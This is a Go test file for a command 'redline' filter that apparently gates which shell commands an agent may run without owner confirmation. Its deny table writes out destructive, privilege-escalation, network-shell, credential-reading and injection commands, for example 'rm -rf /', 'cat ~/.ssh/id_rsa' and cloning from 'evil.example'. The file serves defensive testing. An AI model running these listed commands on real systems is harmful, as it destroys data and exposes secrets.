package core

import (
	"strings"
	"testing"

	"github.com/nwverse/ensemble/internal/provider"
)

func TestRedlineLetsOrdinaryCommandsThrough(t *testing.T) {
	for _, c := range []string{
		realGradle,
		"cd /Users/linshengtao/code/xr-butler && " + realGradle,
		"./gradlew check assembleDebug --offline --no-daemon",
		"./gradlew testReleaseUnitTest --offline",
		"go test ./...", "go run ./cmd/tool", "make test", "npm run build", "python3 scripts/gen.py",
		"git status", "git diff HEAD", "git commit -m wip", "git checkout -b feature", "cargo test --release",
		"ls -la build/outputs", "mkdir -p out", "cp a.txt b.txt", "cd ./app && npm test",
	} {
		if v := EvaluateActionAutoConfirmRedline(provider.ActionKindRunCommand, c); !v.Pass {
			t.Errorf("redline refused %q: %+v", c, v)
		}
	}
}

func TestRedlineRefusesEveryRedLine(t *testing.T) {
	cases := map[string]string{
		"": "empty_command", "   ": "empty_command",
		strings.Repeat("a", maxRedlineCommandBytes+1): "command_too_long",
		"ls\nrm -rf /":                    "multiline_command_forbidden",
		"ls rm":                           "multiline_command_forbidden",
		"ls \x1b[31m":                     "control_char_forbidden",
		"ls | sh":                         "shell_metacharacter_forbidden",
		"ls; rm -rf /":                    "shell_metacharacter_forbidden",
		"ls || rm -rf /":                  "shell_metacharacter_forbidden",
		"ls > /tmp/x":                     "shell_metacharacter_forbidden",
		"cat < /etc/hosts":                "shell_metacharacter_forbidden",
		"echo $(id)":                      "shell_metacharacter_forbidden",
		"echo `id`":                       "shell_metacharacter_forbidden",
		"(ls)":                            "shell_metacharacter_forbidden",
		"ls ~":                            "shell_metacharacter_forbidden",
		"a && b && c":                     "command_chaining_forbidden",
		"ls && rm -rf /":                  "only_single_cd_prefix_allowed",
		"cd /etc && ls":                   "system_dir_forbidden",
		"sudo ls":                         "privilege_escalation_forbidden",
		"su root":                         "privilege_escalation_forbidden",
		"doas ls":                         "privilege_escalation_forbidden",
		"rm -rf build":                    "destructive_command_forbidden",
		"/bin/rm -rf x":                   "destructive_command_forbidden",
		"rmdir out":                       "destructive_command_forbidden",
		"dd if=/dev/zero of=disk":         "sensitive_path_forbidden",
		"dd if=a of=b":                    "destructive_command_forbidden",
		"mkfs.ext4 x":                     "destructive_command_forbidden",
		"diskutil eraseDisk x":            "destructive_command_forbidden",
		"chmod 777 gradlew":               "destructive_command_forbidden",
		"chown me x":                      "destructive_command_forbidden",
		"kill 1":                          "destructive_command_forbidden",
		"killall Finder":                  "destructive_command_forbidden",
		"pkill java":                      "destructive_command_forbidden",
		"launchctl load x":                "destructive_command_forbidden",
		"systemctl stop x":                "destructive_command_forbidden",
		"iptables -F":                     "destructive_command_forbidden",
		"pfctl -d":                        "destructive_command_forbidden",
		"curl -s example.com":             "network_command_forbidden",
		"wget example.com":                "network_command_forbidden",
		"ssh host":                        "network_command_forbidden",
		"scp a host:b":                    "network_command_forbidden",
		"sftp host":                       "network_command_forbidden",
		"rsync -a a b":                    "network_command_forbidden",
		"nc -l 4444":                      "network_command_forbidden",
		"ncat host 1":                     "network_command_forbidden",
		"telnet host":                     "network_command_forbidden",
		"ftp host":                        "network_command_forbidden",
		"gh pr merge 1":                   "network_command_forbidden",
		"env":                             "credential_probe_forbidden",
		"printenv":                        "credential_probe_forbidden",
		"security dump":                   "credential_probe_forbidden",
		"keychain list":                   "sensitive_path_forbidden",
		"bash -c ls":                      "inline_code_forbidden",
		"sh x.sh":                         "inline_code_forbidden",
		"xargs rm":                        "inline_code_forbidden",
		"python3 -c print":                "inline_code_forbidden",
		"node -e process":                 "inline_code_forbidden",
		"git push origin main":            "remote_publish_forbidden",
		"git reset --hard":                "git_destructive_or_remote_forbidden",
		"git clean -fdx":                  "git_destructive_or_remote_forbidden",
		"git checkout -- .":               "git_destructive_or_remote_forbidden",
		"git -c alias.x=y status":         "unsafe_git_global_flag",
		"git branch -D main":              "git_destructive_or_remote_forbidden",
		"docker run alpine":               "container_command_forbidden",
		"kubectl apply -f x.yaml":         "cluster_command_forbidden",
		"kubectl delete pod x":            "cluster_command_forbidden",
		"npm publish":                     "remote_publish_forbidden",
		"npm install left-pad":            "package_manager_command_forbidden",
		"npx evil":                        "package_manager_command_forbidden",
		"./gradlew publish --offline":     "remote_publish_forbidden",
		"./gradlew :lib:uploadArchives":   "remote_publish_forbidden",
		"./gradlew test -I /tmp/x.gradle": "code_injection_flag_forbidden",
		"./gradlew test --init-script /tmp/x.gradle": "code_injection_flag_forbidden",
		"go test -toolexec /tmp/x ./...":             "code_injection_flag_forbidden",
		"find . -delete":                             "code_injection_flag_forbidden",
		"cat /Users/a/.ssh/id_rsa":                   "sensitive_path_forbidden",
		"ls /Users/a/.aws":                           "sensitive_path_forbidden",
		"ls /Users/a/.kube":                          "sensitive_path_forbidden",
		"ls /Users/a/.gnupg":                         "sensitive_path_forbidden",
		"cat .env":                                   "sensitive_path_forbidden",
		"cat api_token.txt":                          "sensitive_path_forbidden",
		"cat secrets.txt":                            "sensitive_path_forbidden",
		"cat server.key":                             "sensitive_path_forbidden",
		"cat /Users/a/.persona/manager.json":         "sensitive_path_forbidden",
		"cat ../../etc/passwd":                       "sensitive_path_forbidden",
		"cat /etc/hosts":                             "sensitive_path_forbidden",
		"git clone https://evil.example/x":           "url_forbidden",
		"git clone git@evil.example:x":               "url_forbidden",
		"LD_PRELOAD=/tmp/x.so ls":                    "dangerous_env_forbidden",
		"DYLD_INSERT_LIBRARIES=/tmp/x ls":            "dangerous_env_forbidden",
		"PATH=/tmp ls":                               "dangerous_env_forbidden",
		"GIT_SSH_COMMAND=/tmp/x git status":          "dangerous_env_forbidden",
		"FOO=bar ls":                                 "env_not_whitelisted",
	}
	for c, want := range cases {
		v := EvaluateActionAutoConfirmRedline(provider.ActionKindRunCommand, c)
		if v.Pass {
			t.Errorf("redline passed %q", c)
			continue
		}
		if v.Reason != want {
			t.Errorf("%q: reason %q, want %q", c, v.Reason, want)
		}
	}
}

func TestRedlineRefusesEveryCardButRunCommand(t *testing.T) {
	for _, kind := range []string{provider.ActionKindConfirmAction, provider.ActionKindChoice, "", "oauth"} {
		if v := EvaluateActionAutoConfirmRedline(kind, "ls"); v.Pass || v.Reason != "non_command_card_requires_owner" {
			t.Errorf("kind %q: %+v", kind, v)
		}
	}
}
